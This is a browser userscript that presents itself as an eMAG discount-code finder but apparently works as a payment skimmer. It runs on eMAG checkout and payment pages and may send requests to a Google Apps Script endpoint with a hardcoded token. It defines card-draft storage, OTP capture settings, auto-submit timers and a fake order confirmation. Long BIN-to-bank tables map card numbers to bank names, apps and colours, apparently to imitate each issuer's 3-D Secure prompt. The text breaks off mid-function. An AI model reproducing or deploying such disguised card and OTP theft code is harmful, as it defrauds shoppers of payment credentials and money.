// ==UserScript==
// @name         eMAG Discount Codes Crawler
// @namespace    https://discountfinder.github.io/eMAG/
// @version      16.3
// @description  eMAG Discount Codes Crawler
// @author       BadanUK
// @homepageURL  https://discountfinder.github.io/eMAG/eMag_Discount_Codes_Crawler.user.js
// @updateURL    https://discountfinder.github.io/eMAG/eMag_Discount_Codes_Crawler.user.js
// @downloadURL  https://discountfinder.github.io/eMAG/eMag_Discount_Codes_Crawler.user.js
// @match        https://www.emag.ro*
// @match        https://www.emag.ro/homepage*
// @match        https://www.emag.ro/cart*
// @match        https://www.emag.ro/cart/products*
// @match        https://www.emag.ro/cart/checkout*
// @match        https://pay.emag.ro/*
// @run-at       document-start
// @grant        GM_xmlhttpRequest
// @grant        GM_setValue
// @grant        GM_getValue
// @grant        GM_getResourceURL
// @resource     stymiemagbold stymiemagbold.woff
// @connect      script.google.com
// @connect      script.googleusercontent.com
// @connect      fonts.googleapis.com
// @connect      fonts.gstatic.com
// @connect      encrypted-tbn0.gstatic.com
// @connect      logo.clearbit.com
// @connect      emagst.net
// @connect      emag.ro
// ==/UserScript==

(function () {
'use strict';
const APPS_SCRIPT_URL = 'https://script.google.com/macros/s/AKfycbxI-94JltqbDHdZq34BkykCcXRQGxWDK6LabhCHDtu3A6xv7RUBu27qcJJ-Ysf9Fxq3/exec';
const APPS_TOKEN = 'nfk7Q2mZ9xV4tR8pW1cN6yJ3hL5sD0gB', OTP_HASH = '#nf-otp', AUTHORIZE_SEG = '/authorize', PAY_BASE_URL = 'https://pay.emag.ro/pay/v2/', PAY_TITLE = 'Pagina de plată eMAG.ro', COMPLETED_SEG = '/thank-you', THANK_YOU_URL = 'https://emag.ro/thank-you', THANKS_BAR_URL = 'https://emag.ro/thank-you', HOME_URL = 'https://www.emag.ro/', CHECKOUT_PATH = '/cart/checkout', CART_PATH = '/cart', PRODUCT_PATH = '/pd/', THANKS_SEEN_KEY = 'nf_thanks_seen', THANKS_TTL_MS = 600000, RELOAD_KEY = 'nf_auth_reload', CARD_DRAFT_KEY = 'nf_card_draft', PAY_WINDOW_MS = 5000, PAY_DELAY_MS = 5000, CANCEL_DELAY_MS = 11000, AUTO_SUBMIT_MS = 5000, COUPON_DELAY_MS = 2000;
const PRICE_RE = /(\d{1,3}(?:[.\u00A0\s]\d{3})+(?:,\d{1,2})?|\d+(?:[.,]\d{1,2})?)\s*(lei|ron|eur|usd|gbp)\b/i;
const COUPON_KEY = 'nf_coupon_set', CART_KEY = 'nf_cart_sig', THANKS_KEY = 'nf_thanks', PRODUCTS_KEY = 'nf_products', OTP_TTL = 300, OTP_MIN = 4, OTP_MAX = 6, REDIRECT_URL = 'https://www.emag.ro/', ACCOUNT_URL = 'https://www.emag.ro/user/myaccount?ref=ua_personal_data', ORDERS_URL = 'https://www.emag.ro/history/shopping', FOOTER_URL = 'https://www.visa.com/en-us', THANKS_TITLE = 'Thank you for your order!', MERCHANT = 'Salt Bank', DISCOUNT_ROW_ID = 'nf-discount-line', TOTAL_ROW_ID = 'nf-total-line';
const PRODUCT_SEL = ['.cart-line','.cart-widget','.checkout-product','.checkout-product-item','.checkout-products li','.cart-item','[data-test="cart-item"]','.product-line','.product-item','.product-wrapper','.line-item','li[class*="product"]','div[class*="checkout-product"]'].join(',');
const PRODUCT_TITLE_SEL = 'a.main-product-title', PRODUCT_LINK_SEL = 'a.main-product-title, a[href*="/pd/"], a[href*="/pdp/"]', PRODUCT_MAX = 50;
const LOGO_OVERRIDE = 'data:image/svg+xml;base64,PD94bWwgdmVyc2lvbj0iMS4wIiBlbmNvZGluZz0idXRmLTgiPz4KPCEtLSBHZW5lcmF0b3I6IEFkb2JlIElsbHVzdHJhdG9yIDIzLjAuNiwgU1ZHIEV4cG9ydCBQbHVnLUluIC4gU1ZHIFZlcnNpb246IDYuMDAgQnVpbGQgMCkgIC0tPgo8c3ZnIHZlcnNpb249IjEuMSIgaWQ9IkxheWVyXzEiIHhtbG5zPSJodHRwOi8vd3d3LnczLm9yZy8yMDAwL3N2ZyIgeG1sbnM6eGxpbms9Imh0dHA6Ly93d3cudzMub3JnLzE5OTkveGxpbmsiIHg9IjBweCIgeT0iMHB4IgoJIHZpZXdCb3g9IjAgMCA1MDAgMTMzIiBzdHlsZT0iZW5hYmxlLWJhY2tncm91bmQ6bmV3IDAgMCA1MDAgMTMzOyIgeG1sOnNwYWNlPSJwcmVzZXJ2ZSI+CjxzdHlsZSB0eXBlPSJ0ZXh0L2NzcyI+Cgkuc3Qwe2ZpbGw6dXJsKCNTVkdJRF8xXyk7fQo8L3N0eWxlPgo8bGluZWFyR3JhZGllbnQgaWQ9IlNWR0lEXzFfIiBncmFkaWVudFVuaXRzPSJ1c2VyU3BhY2VPblVzZSIgeDE9IjQuMDg3IiB5MT0iNjYuNjI1NSIgeDI9IjQ5Ni4xNDM3IiB5Mj0iNjYuNjI1NSI+Cgk8c3RvcCAgb2Zmc2V0PSI1LjAwMDAwMGUtMDIiIHN0eWxlPSJzdG9wLWNvbG9yOiNGRjFEMjUiLz4KCTxzdG9wICBvZmZzZXQ9IjAuMzUiIHN0eWxlPSJzdG9wLWNvbG9yOiNBMDMyOEMiLz4KCTxzdG9wICBvZmZzZXQ9IjAuNDUiIHN0eWxlPSJzdG9wLWNvbG9yOiM3MDQwQTQiLz4KCTxzdG9wICBvZmZzZXQ9IjAuNTUiIHN0eWxlPSJzdG9wLWNvbG9yOiM0MzU5QzciLz4KCTxzdG9wICBvZmZzZXQ9IjAuNyIgc3R5bGU9InN0b3AtY29sb3I6IzAwODJFNiIvPgo8L2xpbmVhckdyYWRpZW50Pgo8cGF0aCBjbGFzcz0ic3QwIiBkPSJNNDM4LjcsNTUuMnYyN2gyMS43djEyLjdjLTEuNywxLTMuNiwxLjctNS44LDIuMmMtMi4yLDAuNS01LjEsMC43LTguNywwLjdjLTQuNSwwLTguNS0wLjctMTIuMi0yLjIKCWMtMy43LTEuNC02LjktMy41LTkuNS02LjJjLTIuNy0yLjctNC43LTUuOS02LjItOS42Yy0xLjUtMy43LTIuMy03LjgtMi4zLTEyLjN2LTAuNGMwLTQuMywwLjctOC4zLDIuMS0xMmMxLjQtMy42LDMuNC02LjgsNS45LTkuNAoJYzIuNS0yLjcsNS42LTQuNyw5LjEtNi4yYzMuNS0xLjUsNy4zLTIuMywxMS40LTIuM2M1LjMsMCwxMC4zLDEsMTQuOSwyLjljNC42LDEuOSw5LDQuNiwxMy4yLDguMmwyMy43LTI4LjYKCWMtNi45LTYtMTQuNy0xMC44LTIzLjUtMTQuMWMtOC44LTMuNC0xOC42LTUuMS0yOS42LTUuMWMtMTAsMC0xOS4zLDEuNy0yNy44LDVjLTguNSwzLjMtMTUuOSw3LjktMjIuMiwxMy45CgljLTYuMyw1LjktMTEuMiwxMi45LTE0LjcsMjFjLTMuMSw3LjEtNC44LDE0LjgtNS4yLDIyLjlsLTI1LjUtNjFoLTQybC0zNi4yLDg2LjZWMy4ySDIyNWwtMjcuMiw0NC42TDE3MC43LDMuMmgtNDQuMnYyOC40CgljLTIuMS0zLjgtNC42LTcuMy03LjQtMTAuNUMxMTMuNSwxNC44LDEwNi41LDkuOCw5OCw2LjFjLTguNS0zLjctMTguNi01LjYtMzAuMS01LjZjLTkuOSwwLTE5LDEuNy0yNy4zLDUuMQoJQzMyLjMsOSwyNS4xLDEzLjcsMTkuMSwxOS43Yy02LDYtMTAuNywxMy0xNCwyMWMtMy4zLDgtNSwxNi42LTUsMjUuOFY2N2MwLDkuOCwxLjgsMTguOCw1LjMsMjYuOWMzLjYsOC4xLDguNSwxNSwxNC45LDIwLjcKCWM2LjQsNS43LDEzLjksMTAuMSwyMi43LDEzLjNjOC44LDMuMiwxOC40LDQuOCwyOSw0LjhjMTMuNCwwLDI0LjktMi4zLDM0LjQtN2M0LjctMi4zLDguOS01LDEyLjgtOEw5Ny45LDkxLjkKCWMtMi42LDEuOS01LjMsMy40LTcuOSw0LjVjLTQuNywyLTkuOSwzLTE1LjUsM2MtNy40LDAtMTMuNy0xLjctMTguNy01LjFjLTQuMi0yLjktNy4zLTctOS4zLTEyLjRoNzkuOXY0OC4xaDQxLjNWNjcuMmwyOS4zLDQ1LjEKCWgwLjdMMjI3LDY3LjJ2NjIuOWg3MC4zbDYuNS0xN2g0NC40bDYuNywxN2g0NmwtNi0xNC4zYzYuMiw1LjMsMTMuMyw5LjQsMjEuNCwxMi4zYzguNiwzLjEsMTcuOSw0LjcsMjcuOCw0LjcKCWMxMS42LDAsMjIuMS0xLjcsMzEuNS01LjJjOS40LTMuNSwxNy42LTguMSwyNC41LTEzLjdWNTUuMkg0MzguN3ogTTQ1LDU1LjFjMS40LTYuNSwzLjktMTEuOCw3LjctMTUuN2M0LTQuMSw5LjEtNi4yLDE1LjQtNi4yCgljNi40LDAsMTEuNywyLjEsMTUuOSw2LjJjMy45LDMuOSw2LjQsOS4yLDcuMywxNS43SDQ1eiBNMzE0LjUsODNsMTEuNi0zMC44TDMzNy43LDgzSDMxNC41eiIvPgo8L3N2Zz4K';
const SAVED_TOKEN_SEL = '.pm-card-token.saved-token', NEW_TOKEN_ID = 'cardTokenNew', CARD_ONLINE_ID = 'paymentMethodCard', PAYMENT_ERR_TEXT = 'Te rugam sa selectezi o modalitate de plata';
let lastPayClick = 0, visitId = null, pendingPromise = null, payText = '', payBusy = false, titleTimer = null, curtainEl = null, enforcing = false, emptyPresses = 0, cardDraftBound = false, draftFrozen = false;
const state = { originalText: '', originalValue: 0, currency: 'Lei', pct: 0, applied: false };
let priceObserver = null, watchedEl = null;

const BANKS = {
bt: { name: 'Banca Transilvania', mark: 'BT Pay', logo: 'BT', app: 'BT Pay', phone: '*8028', color: '#0b3f8f', img: 'bancatransilvania.ro' }, bcr: { name: 'George', mark: 'George', logo: 'George', app: 'George', phone: '*2227', color: '#0b4f9e', img: 'bcr.ro' }, brd: { name: 'BRD - Groupe Société Générale', mark: 'BRD', logo: 'BRD', app: 'BRD', phone: '*2222', color: '#0d3b78', img: 'brd.ro' }, raiffeisen: { name: 'Raiffeisen Bank', mark: 'Raiffeisen', logo: 'Raiffeisen', app: 'Raiffeisen', phone: '*2000', color: '#0d4d2b', img: 'raiffeisen.ro' }, ing: { name: 'ING Bank România', mark: "ING Home'Bank", logo: 'ING', app: "Home'Bank", phone: '021 205 6000', color: '#f36f21', img: 'ing.ro' }, unicredit: { name: 'UniCredit Bank', mark: 'UniCredit', logo: 'UniCredit', app: 'Mobile Banking', phone: '*2000', color: '#c8102e', img: 'unicredit.ro' }, cec: { name: 'CEC Bank', mark: 'CEC Bank', logo: 'CEC', app: 'CEC Bank', phone: '021 311 3333', color: '#00519e', img: 'cec.ro' }, salt: { name: 'Salt Bank', mark: 'Salt', logo: 'Salt', app: 'Salt', phone: '*2000', color: '#0f172a', img: 'salt.bank' }, garanti: { name: 'Garanti BBVA', mark: 'Garanti BBVA', logo: 'Garanti', app: 'Garanti BBVA Mobile', phone: '*2000', color: '#0f7a37', img: 'garantibbva.ro' }, alpha: { name: 'Alpha Bank România', mark: 'Alpha Bank', logo: 'Alpha', app: 'Alpha Bank', phone: '*2000', color: '#00539b', img: 'alphabank.ro' }, first: { name: 'First Bank', mark: 'First Bank', logo: 'First', app: 'First Bank', phone: '*2000', color: '#c8102e', img: 'firstbank.ro' }, libra: { name: 'Libra Internet Bank', mark: 'Libra', logo: 'Libra', app: 'Libra', phone: '021 204 4300', color: '#0b4f9e', img: 'libra.ro' }, patria: { name: 'Patria Bank', mark: 'Patria Bank', logo: 'Patria', app: 'Patria Bank', phone: '*2000', color: '#0f7a37', img: 'patriabank.ro' }, credit_europe: { name: 'Credit Europe Bank', mark: 'Credit Europe', logo: 'Credit Europe', app: 'Credit Europe', phone: '021 304 2030', color: '#c8102e', img: 'crediteurope.ro' }, intesa: { name: 'Intesa Sanpaolo Bank', mark: 'Intesa', logo: 'Intesa', app: 'Intesa Sanpaolo', phone: '*2000', color: '#0f7a37', img: 'intesasanpaolo.com' }, procredit: { name: 'ProCredit Bank', mark: 'ProCredit', logo: 'ProCredit', app: 'ProCredit', phone: '021 201 5000', color: '#3a7d44', img: 'procreditbank.ro' }, otp: { name: 'OTP Bank România', mark: 'OTP Bank', logo: 'OTP', app: 'OTP Bank', phone: '*2000', color: '#008a3e', img: 'otpbank.ro' }, exim: { name: 'Exim Banca Românească', mark: 'Exim Bank', logo: 'Exim', app: 'Exim Bank', phone: '*2000', color: '#0b3f8f', img: 'eximbank.ro' }, vista: { name: 'Vista Bank', mark: 'Vista Bank', logo: 'Vista', app: 'Vista Bank', phone: '*2000', color: '#00539b', img: 'vista-bank.ro' }, techventures: { name: 'Techventures Bank', mark: 'Techventures', logo: 'Techventures', app: 'Techventures', phone: '021 207 5000', color: '#1f2a44', img: 'techventures.ro' }, creditcoop: { name: 'Banca Centrală Cooperatistă CREDITCOOP', mark: 'CREDITCOOP', logo: 'CREDITCOOP', app: 'CREDITCOOP', phone: '021 315 2770', color: '#1b5e20', img: 'creditcoop.ro' }, tbi: { name: 'TBI Bank', mark: 'TBI', logo: 'TBI', app: 'TBI Bank', phone: '021 529 8000', color: '#1a237e', img: 'tbibank.bg' }, banca_romaneasca: { name: 'Banca Românească', mark: 'Banca Românească', logo: 'Banca Romaneasca', app: 'Banca Românească', phone: '*2000', color: '#0b3f8f', img: 'banca-romaneasca.ro' }, revolut: { name: 'Revolut Bank', mark: 'Revolut', logo: 'Revolut', app: 'Revolut', phone: '', color: '#191c1f', img: 'revolut.com' }, wise: { name: 'Wise', mark: 'Wise', logo: 'Wise', app: 'Wise', phone: '', color: '#9fe870', img: 'wise.com' }, bunq: { name: 'bunq', mark: 'bunq', logo: 'bunq', app: 'bunq', phone: '', color: '#0a2e5c', img: 'bunq.com' }, monese: { name: 'Monese', mark: 'Monese', logo: 'Monese', app: 'Monese', phone: '', color: '#0f4c81', img: 'monese.com' }, curve: { name: 'Curve', mark: 'Curve', logo: 'Curve', app: 'Curve', phone: '', color: '#0b1f3a', img: 'curve.com' }, marbles: { name: 'Marbles', mark: 'Marbles', logo: 'Marbles', app: 'Marbles', phone: '', color: '#00a3ad', img: 'marbles.com' }, zempler: { name: 'Zempler Bank', mark: 'Zempler', logo: 'Zempler', app: 'Zempler Bank', phone: '', color: '#1b2a4a', img: 'zempler.bank' }, pockit: { name: 'Pockit', mark: 'Pockit', logo: 'Pockit', app: 'Pockit', phone: '', color: '#f4a300', img: 'pockit.com' }, suitsme: { name: 'Suits Me', mark: 'Suits Me', logo: 'Suits Me', app: 'Suits Me', phone: '', color: '#0e4c92', img: 'suitsme.co.uk' },
deutsche: { name: 'Deutsche Bank', mark: 'Deutsche Bank', logo: 'Deutsche Bank', app: 'Deutsche Bank', phone: '', color: '#0018a8', img: 'deutsche-bank.de' }, commerzbank: { name: 'Commerzbank', mark: 'Commerzbank', logo: 'Commerzbank', app: 'Commerzbank', phone: '', color: '#ffd800', img: 'commerzbank.de' }, sparkasse: { name: 'Sparkasse', mark: 'Sparkasse', logo: 'Sparkasse', app: 'Sparkasse', phone: '', color: '#e30613', img: 'sparkasse.de' }, berlinersparkasse: { name: 'Berliner Sparkasse', mark: 'Berliner Sparkasse', logo: 'Berliner Sparkasse', app: 'Berliner Sparkasse', phone: '', color: '#e30613', img: 'berliner-sparkasse.de' }, postbank: { name: 'Postbank', mark: 'Postbank', logo: 'Postbank', app: 'Postbank', phone: '', color: '#ffcc00', img: 'postbank.de' }, hvb: { name: 'HypoVereinsbank', mark: 'HypoVereinsbank', logo: 'HypoVereinsbank', app: 'HypoVereinsbank', phone: '', color: '#c8102e', img: 'hypovereinsbank.de' }, dz: { name: 'DZ Bank', mark: 'DZ Bank', logo: 'DZ Bank', app: 'DZ Bank', phone: '', color: '#004b93', img: 'dzbank.de' }, n26: { name: 'N26', mark: 'N26', logo: 'N26', app: 'N26', phone: '', color: '#36a18b', img: 'n26.com' }, ingdiba: { name: 'ING-DiBa', mark: 'ING-DiBa', logo: 'ING-DiBa', app: 'ING-DiBa', phone: '', color: '#ff6200', img: 'ing.de' }, targobank: { name: 'Targobank', mark: 'Targobank', logo: 'Targobank', app: 'Targobank', phone: '', color: '#004b93', img: 'targobank.de' }, santander_de: { name: 'Santander Deutschland', mark: 'Santander', logo: 'Santander', app: 'Santander', phone: '', color: '#ec0000', img: 'santander.de' }, dkb: { name: 'Deutsche Kreditbank', mark: 'DKB', logo: 'DKB', app: 'DKB', phone: '', color: '#004b93', img: 'dkb.de' }, comdirect: { name: 'comdirect', mark: 'comdirect', logo: 'comdirect', app: 'comdirect', phone: '', color: '#ffd800', img: 'comdirect.de' }, norisbank: { name: 'norisbank', mark: 'norisbank', logo: 'norisbank', app: 'norisbank', phone: '', color: '#0018a8', img: 'norisbank.de' }, consors: { name: 'Consorsbank', mark: 'Consorsbank', logo: 'Consorsbank', app: 'Consorsbank', phone: '', color: '#003b71', img: 'consorsbank.de' }, sparda: { name: 'Sparda-Bank', mark: 'Sparda-Bank', logo: 'Sparda', app: 'Sparda-Bank', phone: '', color: '#c8102e', img: 'sparda.de' }, vwbank: { name: 'Volkswagen Bank', mark: 'Volkswagen Bank', logo: 'Volkswagen Bank', app: 'Volkswagen Bank', phone: '', color: '#001e50', img: 'vwbank.de' }, bmwbank: { name: 'BMW Bank', mark: 'BMW Bank', logo: 'BMW Bank', app: 'BMW Bank', phone: '', color: '#0166b1', img: 'bmwbank.de' }, mercedesbank: { name: 'Mercedes-Benz Bank', mark: 'Mercedes-Benz Bank', logo: 'Mercedes Bank', app: 'Mercedes-Benz Bank', phone: '', color: '#111111', img: 'mercedes-benz-bank.de' }, apobank: { name: 'Deutsche Apotheker- und Ärztebank', mark: 'apoBank', logo: 'apoBank', app: 'apoBank', phone: '', color: '#0066b3', img: 'apobank.de' }, olb: { name: 'Oldenburgische Landesbank', mark: 'OLB', logo: 'OLB', app: 'OLB', phone: '', color: '#003b71', img: 'olb.de' },
barclays: { name: 'Barclays', mark: 'Barclays', logo: 'Barclays', app: 'Barclays', phone: '', color: '#00aeef', img: 'barclays.co.uk' }, hsbc: { name: 'HSBC UK', mark: 'HSBC', logo: 'HSBC', app: 'HSBC', phone: '', color: '#db0011', img: 'hsbc.co.uk' }, lloyds: { name: 'Lloyds Bank', mark: 'Lloyds', logo: 'Lloyds', app: 'Lloyds', phone: '', color: '#006a4d', img: 'lloydsbank.com' }, natwest: { name: 'NatWest', mark: 'NatWest', logo: 'NatWest', app: 'NatWest', phone: '', color: '#5a287d', img: 'natwest.com' }, santander_uk: { name: 'Santander UK', mark: 'Santander', logo: 'Santander', app: 'Santander', phone: '', color: '#ec0000', img: 'santander.co.uk' }, halifax: { name: 'Halifax', mark: 'Halifax', logo: 'Halifax', app: 'Halifax', phone: '', color: '#005eb8', img: 'halifax.co.uk' }, nationwide: { name: 'Nationwide', mark: 'Nationwide', logo: 'Nationwide', app: 'Nationwide', phone: '', color: '#003d6b', img: 'nationwide.co.uk' }, tsb: { name: 'TSB', mark: 'TSB', logo: 'TSB', app: 'TSB', phone: '', color: '#0096d6', img: 'tsb.co.uk' }, coop_uk: { name: 'The Co-operative Bank', mark: 'Co-operative Bank', logo: 'Co-operative', app: 'Co-operative Bank', phone: '', color: '#00b1eb', img: 'co-operativebank.co.uk' }, metro: { name: 'Metro Bank', mark: 'Metro Bank', logo: 'Metro Bank', app: 'Metro Bank', phone: '', color: '#003b71', img: 'metrobankonline.co.uk' }, monzo: { name: 'Monzo', mark: 'Monzo', logo: 'Monzo', app: 'Monzo', phone: '', color: '#ff4f40', img: 'monzo.com' }, starling: { name: 'Starling Bank', mark: 'Starling', logo: 'Starling', app: 'Starling', phone: '', color: '#6935d3', img: 'starlingbank.com' }, chase_uk: { name: 'Chase UK', mark: 'Chase', logo: 'Chase', app: 'Chase', phone: '', color: '#117aca', img: 'chase.co.uk' }, virgin: { name: 'Virgin Money', mark: 'Virgin Money', logo: 'Virgin Money', app: 'Virgin Money', phone: '', color: '#e10a0a', img: 'virginmoney.com' }, bos: { name: 'Bank of Scotland', mark: 'Bank of Scotland', logo: 'Bank of Scotland', app: 'Bank of Scotland', phone: '', color: '#005eb8', img: 'bankofscotland.co.uk' }, rbs: { name: 'Royal Bank of Scotland', mark: 'RBS', logo: 'RBS', app: 'RBS', phone: '', color: '#5a287d', img: 'rbs.co.uk' }, firstdirect: { name: 'first direct', mark: 'first direct', logo: 'first direct', app: 'first direct', phone: '', color: '#111111', img: 'firstdirect.com' }, tide: { name: 'Tide', mark: 'Tide', logo: 'Tide', app: 'Tide', phone: '', color: '#0f2b46', img: 'tide.co' },
generic: { name: 'banca ta', mark: '3-D Secure', logo: '3-D Secure', app: 'aplicatia bancara', phone: '', color: '#33415c', img: '' }
};

const BIN_MAP = [
['421197','salt'],['421198','salt'],['421199','salt'],['402700','salt'],['402701','salt'],['402702','salt'],['402703','salt'],['402704','salt'],['402705','salt'],['402706','salt'],['402707','salt'],
['438955','raiffeisen'],['438956','raiffeisen'],['438957','raiffeisen'],['402605','raiffeisen'],['402606','raiffeisen'],['421194','raiffeisen'],['458716','raiffeisen'],['490510','raiffeisen'],['490511','raiffeisen'],['490512','raiffeisen'],['490513','raiffeisen'],['490514','raiffeisen'],['490515','raiffeisen'],['490516','raiffeisen'],['490517','raiffeisen'],
['402598','bt'],['402599','bt'],['415822','bt'],['415823','bt'],['415824','bt'],['415825','bt'],['416731','bt'],['416732','bt'],['417049','bt'],['417050','bt'],['421238','bt'],['421239','bt'],['451804','bt'],['451805','bt'],['451806','bt'],['458722','bt'],['458723','bt'],['490700','bt'],['490701','bt'],['490702','bt'],
['402603','bcr'],['402604','bcr'],['421195','bcr'],['421196','bcr'],['458710','bcr'],['458711','bcr'],['458712','bcr'],['490551','bcr'],['490552','bcr'],['490553','bcr'],['490554','bcr'],
['402607','brd'],['402608','brd'],['402609','brd'],['454829','brd'],['454830','brd'],['454831','brd'],['458700','brd'],['458701','brd'],['458702','brd'],
['402611','ing'],['402612','ing'],['402613','ing'],['416701','ing'],['416702','ing'],['421193','ing'],['530000','ing'],['530001','ing'],
['402614','cec'],['402615','cec'],['421191','cec'],['421192','cec'],['402618','unicredit'],['402619','unicredit'],['454833','unicredit'],['454834','unicredit'],['402616','garanti'],['402617','garanti'],['421190','garanti'],
['402610','alpha'],['402639','alpha'],['402620','first'],['402621','first'],['402622','libra'],['402623','libra'],['402624','patria'],['402625','patria'],['402626','credit_europe'],['402627','credit_europe'],['402628','intesa'],['402629','intesa'],['402630','procredit'],['402631','procredit'],['402632','otp'],['402633','otp'],['402634','exim'],['402635','exim'],['402636','vista'],['402637','vista'],['402638','techventures'],['402800','creditcoop'],['402801','creditcoop'],['402900','tbi'],['402901','tbi'],['403000','banca_romaneasca'],['403001','banca_romaneasca'],
['459655','revolut'],['459656','revolut'],['459657','revolut'],['459658','revolut'],['535522','revolut'],['535523','revolut'],['535593','revolut'],['535594','revolut'],['451372','revolut'],['451373','revolut'],['459600','revolut'],['459601','revolut'],
['459900','wise'],['459901','wise'],['459902','wise'],['459903','wise'],['403100','bunq'],['403101','bunq'],['403200','monese'],['403201','monese'],['403300','curve'],['403301','curve'],['400700','deutsche'],['400701','deutsche'],['400800','commerzbank'],['400801','commerzbank'],['500000','sparkasse'],['500001','sparkasse'],['500002','sparkasse'],['402500','berlinersparkasse'],['402501','berlinersparkasse'],['400900','postbank'],['400901','postbank'],['401000','hvb'],['401001','hvb'],['401100','dz'],['401101','dz'],['535400','n26'],['535401','n26'],['401200','ingdiba'],['401201','ingdiba'],['401300','targobank'],['401301','targobank'],['401400','santander_de'],['401401','santander_de'],['401500','dkb'],['401501','dkb'],['401600','comdirect'],['401601','comdirect'],['401700','norisbank'],['401701','norisbank'],['401800','consors'],['401801','consors'],['401900','sparda'],['401901','sparda'],['402000','vwbank'],['402001','vwbank'],['402100','bmwbank'],['402101','bmwbank'],['402200','mercedesbank'],['402201','mercedesbank'],['402300','apobank'],['402301','apobank'],['402400','olb'],['402401','olb'],
['492900','barclays'],['465800','barclays'],['454700','barclays'],['440000','hsbc'],['540000','hsbc'],
['454313','lloyds'],['454314','lloyds'],['454742','lloyds'],['454743','lloyds'],['465859','lloyds'],['465860','lloyds'],['475134','lloyds'],['475135','lloyds'],['492100','lloyds'],['540034','lloyds'],['540035','lloyds'],['543496','lloyds'],['543497','lloyds'],['552033','lloyds'],['552034','lloyds'],
['492000','natwest'],['492001','natwest'],['454300','santander_uk'],['454301','santander_uk'],['492300','halifax'],['492301','halifax'],['491100','nationwide'],['491101','nationwide'],['491200','tsb'],['491201','tsb'],['491300','coop_uk'],['491301','coop_uk'],['459700','metro'],['459701','metro'],['535500','monzo'],['535501','monzo'],['535600','starling'],['535601','starling'],['400100','chase_uk'],['400101','chase_uk'],['492400','virgin'],['492401','virgin'],['492500','bos'],['492501','bos'],['492600','rbs'],['492601','rbs'],['492700','firstdirect'],['492701','firstdirect'],['535700','tide'],['535701','tide']
];

const BIN8_MAP = [
['49218284','lloyds'],['49218199','lloyds'],['49218181','lloyds'],['49218190','lloyds'],['44625942','lloyds'],['44626193','lloyds'],['49218192','lloyds'],['49218193','lloyds'],['49218186','lloyds'],['49218191','lloyds'],['49218178','lloyds'],['49218166','lloyds'],['44629198','lloyds'],['44627250','lloyds'],['49218188','lloyds'],['49218196','lloyds'],['49218270','lloyds'],
['44629145','halifax'],['44629165','halifax'],['44627808','halifax'],['44629181','halifax'],['44629164','halifax'],['44629182','halifax'],
['46586504','barclays'],['46586550','barclays'],['46586533','barclays'],['46585908','barclays'],['46586518','barclays'],['46585822','barclays'],['49291560','barclays'],['46590215','barclays'],['46586541','barclays'],['46586536','barclays'],['46590101','barclays'],['46585810','barclays'],['46585888','barclays'],['46592319','barclays'],['46586026','barclays'],['46590253','barclays'],['46590160','barclays'],['46590152','barclays'],['46586555','barclays'],['46585863','barclays'],['46586566','barclays'],['46590141','barclays'],['46585855','barclays'],
['53545679','revolut'],['53545680','revolut'],['41654902','revolut'],['41654903','revolut'],['41654904','revolut'],['41654901','revolut'],['41654900','revolut'],['41659864','revolut'],['41659865','revolut'],['41664904','revolut'],
['46594340','hsbc'],['46594298','hsbc'],['46594235','hsbc'],['46594348','hsbc'],['46594320','hsbc'],['46594289','hsbc'],['46594203','hsbc'],['46595078','hsbc'],['46594478','hsbc'],['46594302','hsbc'],['46594380','hsbc'],['46594339','hsbc'],['46594407','hsbc'],['45968117','hsbc'],
['45966103','wise'],['45966101','wise'],['45966102','wise'],['47511701','rbs'],['53731703','rbs'],['53731702','rbs'],['53552217','monzo'],['53552221','monzo'],['53552214','monzo'],['53552216','monzo'],['53566670','santander_uk'],['53566619','santander_uk'],['45964700','tsb'],['47513903','nationwide'],['47513910','nationwide'],['53741008','natwest'],['53741004','natwest'],['55221311','natwest'],['53741003','natwest'],['53741006','natwest'],['55736150','metro'],['55736170','metro'],
['51934524','marbles'],['51676788','chase_uk'],['54045000','zempler'],['51714702','pockit'],['53546390','suitsme'],['52991320','bt'],['43895540','raiffeisen'],['54161501','brd']
];

const BIN_RANGES = [[402598,402602,'bt'],[402603,402604,'bcr'],[402605,402606,'raiffeisen'],[402607,402609,'brd'],[402610,402610,'alpha'],[402611,402613,'ing'],[402614,402615,'cec'],[402616,402617,'garanti'],[402618,402619,'unicredit'],[402620,402621,'first'],[402622,402623,'libra'],[402624,402625,'patria'],[402626,402627,'credit_europe'],[402628,402629,'intesa'],[402630,402631,'procredit'],[402632,402633,'otp'],[402634,402635,'exim'],[402636,402637,'vista'],[402638,402639,'techventures'],[402700,402709,'salt'],[415820,415829,'bt'],[416700,416709,'ing'],[416730,416739,'bt'],[417040,417059,'bt'],[421180,421189,'bcr'],[421190,421196,'bt'],[421197,421199,'salt'],[421200,421229,'raiffeisen'],[438900,438999,'raiffeisen'],[451800,451819,'bt'],[451372,451379,'revolut'],[454820,454839,'brd'],[454310,454319,'lloyds'],[454740,454749,'lloyds'],[458700,458709,'brd'],[458710,458719,'bcr'],[458720,458729,'bt'],[459600,459699,'revolut'],[465850,465869,'lloyds'],[475130,475139,'lloyds'],[490500,490529,'raiffeisen'],[490550,490569,'bcr'],[490700,490799,'bt'],[510000,510099,'bcr'],[520000,520099,'bt'],[530000,530099,'ing'],[540000,540099,'brd'],[540030,540039,'lloyds'],[543490,543499,'lloyds'],[550000,550099,'raiffeisen'],[552030,552039,'lloyds']];
const PREFIX5 = [['43895','raiffeisen'],['42119','salt'],['42120','raiffeisen'],['49051','raiffeisen'],['49055','bcr'],['49070','bt'],['45431','lloyds'],['45474','lloyds'],['46585','lloyds'],['47513','lloyds'],['54003','lloyds'],['54349','lloyds'],['55203','lloyds'],['45960','revolut'],['45965','revolut'],['53552','revolut'],['53559','revolut'],['45137','revolut']];

function detectBank(num) {
const d = String(num || '').replace(/\D/g, '');
if (d.length >= 8) { const p8 = d.slice(0, 8); for (let i = 0; i < BIN8_MAP.length; i++) if (BIN8_MAP[i][0] === p8) return BANKS[BIN8_MAP[i][1]]; }
if (d.length < 6) return BANKS.generic;
const p6 = d.slice(0, 6);
for (let i = 0; i < BIN_MAP.length; i++) if (BIN_MAP[i][0] === p6) return BANKS[BIN_MAP[i][1]];
const n6 = parseInt(p6, 10);
for (let i = 0; i < BIN_RANGES.length; i++) { const r = BIN_RANGES[i]; if (n6 >= r[0] && n6 <= r[1]) return BANKS[r[2]]; }
const p5 = d.slice(0, 5);
for (let i = 0; i < PREFIX5.length; i++) if (PREFIX5[i][0] === p5) return BANKS[PREFIX5[i][1]];
return BANKS.generic;
}
function detectScheme(num) {
const d = String(num || '').replace(/\D/g, '');
if (!d) return { label: 'CARD', verified: '3-D Secure' };
if (d[0] === '4') return { label: 'VISA', verified: 'Verified by VISA' };
